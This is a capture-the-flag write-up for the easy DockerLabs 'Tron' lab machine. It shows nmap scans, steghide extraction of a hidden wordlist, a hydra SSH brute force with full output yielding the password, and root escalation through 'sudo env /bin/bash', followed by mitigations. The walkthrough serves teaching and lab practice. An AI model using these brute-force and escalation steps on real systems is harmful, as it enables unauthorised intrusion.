# 🐳 DockerLabs - Tron


# 📌 General information

| Machine | Difficulty | Author  | Target IP  | Category               |
| ------- | ---------- | ------- | ---------- | ---------------------- |
| Tron    | Easy       | 4nonymo | 172.17.0.2 | Service: ssh (22 port) |

![](Tron.png)


# 🎯 Objective

Identify exposed services, detect vulnerabilities, and gain access to the target system.


# 🛠️ Tools

- ***ping***: Connectivity and range check
- ***nmap***: Port and services scanning, recognition and alternative ssh brute force attack
- ***curl***: web requests
- ***wget***: file download from server
- ***hydra***: ssh brute force attacks


# 🔌 Ports

| Port | Service |
| ---- | ------- |
| 22   | ssh     |


# 🩻 Network scan with ***nmap***

First, search for reachable hosts with
```bash
nmap -sn 172.17.0.0/24
```

![](img_1.png)


# 📡 Connectivity with ***ping***

```bash
ping -c4 172.17.0.2
```

![](img_2.png)


# 🩻 Port scan with ***nmap***

Scan target host ports using `nmap` with

```bash
nmap -p- -Pn -sS -sV -sC -O --min-rate 5000 172.17.0.2
```

![](img_3.png)


# 🌐 Web discovery

Web enumeration using `gobuster`

![](img_4.png)

There's just listed the `index.html` file, so let's request the web page with `curl`

```bash
curl -i http://172.17.0.2
```

![](img_5.png)

There's an image named `tron.jpg`, we downloaded it using `wget` like

```bash
wget http://172.17.0.2/tron.jpg
```

And we get the image below

![](tron.jpg)


# 🕵️‍♂️ Steganography

Let's scan the image with `exiftool` and `steghide`

```bash
exiftool tron.jpg
```

![](img_7.png)

```bash
steghide extract -sf tron.jpg
```

![](img_8.png)

We did not find nothing with `exiftool`, but the `steghide` tool generated a file named `disco.txt`, its content is

![](img_9.png)

this content will be useful later for credentials


# 💣 Brute Force Attack

We can work with a brute force attack using custom credentials for this target host with `hydra`, the result is

```
Hydra v9.9 (c) 2023 by van Hauser/THC & David Maciejak - Please do not use in military or secret service organizations, or fo  
r illegal purposes (this is non-binding, these *** ignore laws and ethics anyway).  
  
Hydra (https://github.com/vanhauser-thc/thc-hydra) starting at 2026-12-22 20:29:14  
[DATA] max 4 tasks per 1 server, overall 4 tasks, 25 login tries (l:1/p:25), ~7 tries per task  
[DATA] attacking ssh://172.17.0.2:22/  
[VERBOSE] Resolving addresses ... [VERBOSE] resolving done  
[INFO] Testing if password authentication is supported by ssh://tron@172.17.0.2:22  
[INFO] Successful, password authentication is supported by ssh://172.17.0.2:22  
[ATTEMPT] target 172.17.0.2 - login "tron" - pass "quorra" - 1 of 25 [child 0] (0/0)  
[ATTEMPT] target 172.17.0.2 - login "tron" - pass "qu0rra" - 2 of 25 [child 1] (0/0)  
[ATTEMPT] target 172.17.0.2 - login "tron" - pass "qu0rr4" - 3 of 25 [child 2] (0/0)  
[ATTEMPT] target 172.17.0.2 - login "tron" - pass "quorr4" - 4 of 25 [child 3] (0/0)  
[ATTEMPT] target 172.17.0.2 - login "tron" - pass "clu" - 5 of 25 [child 1] (0/0)  
[ATTEMPT] target 172.17.0.2 - login "tron" - pass "alan" - 6 of 25 [child 0] (0/0)  
[ATTEMPT] target 172.17.0.2 - login "tron" - pass "4l4n" - 7 of 25 [child 1] (0/0)  
[ATTEMPT] target 172.17.0.2 - login "tron" - pass "al4n" - 8 of 25 [child 2] (0/0)  
[ATTEMPT] target 172.17.0.2 - login "tron" - pass "4lan" - 9 of 25 [child 3] (0/0)  
[ATTEMPT] target 172.17.0.2 - login "tron" - pass "bradley" - 10 of 25 [child 0] (0/0)  
[ATTEMPT] target 172.17.0.2 - login "tron" - pass "perfeccion" - 11 of 25 [child 1] (0/0)  
[ATTEMPT] target 172.17.0.2 - login "tron" - pass "sam" - 12 of 25 [child 2] (0/0)  
[ATTEMPT] target 172.17.0.2 - login "tron" - pass "s4m" - 13 of 25 [child 3] (0/0)  
[ATTEMPT] target 172.17.0.2 - login "tron" - pass "incognoscible" - 14 of 25 [child 0] (0/0)  
[ATTEMPT] target 172.17.0.2 - login "tron" - pass "kevin" - 15 of 25 [child 1] (0/0)  
[ATTEMPT] target 172.17.0.2 - login "tron" - pass "flynn" - 16 of 25 [child 2] (0/0)  
[ATTEMPT] target 172.17.0.2 - login "tron" - pass "disco" - 17 of 25 [child 0] (0/0)  
[ATTEMPT] target 172.17.0.2 - login "tron" - pass "disc" - 18 of 25 [child 2] (0/0)  
[ATTEMPT] target 172.17.0.2 - login "tron" - pass "disc0" - 19 of 25 [child 3] (0/0)  
[ATTEMPT] target 172.17.0.2 - login "tron" - pass "programa" - 20 of 25 [child 1] (0/0)  
[ATTEMPT] target 172.17.0.2 - login "tron" - pass "grid" - 21 of 25 [child 2] (0/0)  
[ATTEMPT] target 172.17.0.2 - login "tron" - pass "red" - 22 of 25 [child 0] (0/0)  
[ATTEMPT] target 172.17.0.2 - login "tron" - pass "imposible" - 23 of 25 [child 3] (0/0)  
[ATTEMPT] target 172.17.0.2 - login "tron" - pass "tr0n" - 24 of 25 [child 3] (0/0)  
[ATTEMPT] target 172.17.0.2 - login "tron" - pass "tron" - 25 of 25 [child 0] (0/0)  
[STATUS] attack finished for 172.17.0.2 (waiting for children to complete tests)  
[22][ssh] host: 172.17.0.2   misc: (null)   login: tron   password: tron  
[VERBOSE] Retrying connection for child 3  
1 of 1 target successfully completed, 1 valid password found  
Hydra (https://github.com/vanhauser-thc/thc-hydra) finished at 2026-12-22 20:29:36
```

And we found the valid credentials with
- ***user: tron***
- ***password: tron***

![](img_10.png)


# 📈 Privilege escalation

Once we're connected to target host using these credentials we can start the privilege escalation using `sudo -l`

![](img_11.png)

The `/usr/bin/env` command is enabled to run with `root` privileges using

```bash
sudo env /bin/bash
```

![](img_12.png)

And now we get ***root access***


# 🚩 Flag

To obtain the flag, we can check the `/root` directory and we found the `sistema.txt` file

![](img_13.png)

When we run the `login_flynn` file a login panel is shown, and we can log using the `quorra` username and password

![](img_14.png)

And ***we obtain the flag!***


# 🔑 Key points

- Vulnerable password in SSH service
- Easy access to possible system users in web page
- Password same as username
- The SSH configuration fails to limit authentication attempts
- `env` command enabled to run as `root`


# ☠️ Impact

- Full system compromise.
- Root level access obtained.


# 🔐 Mitigation

- Use stronger password.
- Add account lockout.
- Use ssh key authentication.
- Use a password that is different from the username
- Take care of what appears on web pages.


# 📜 Conclusion

Target machine exploited successfully

1. Indentify open ports.
2. Web requests to server
3. Using `hydra` or for a brute-force attack through ssh.
4. Valid credentials detection.
5. Connecting via ssh with found credentials.
6. Privilege escalation using `env` as `root`
7. Flag found in system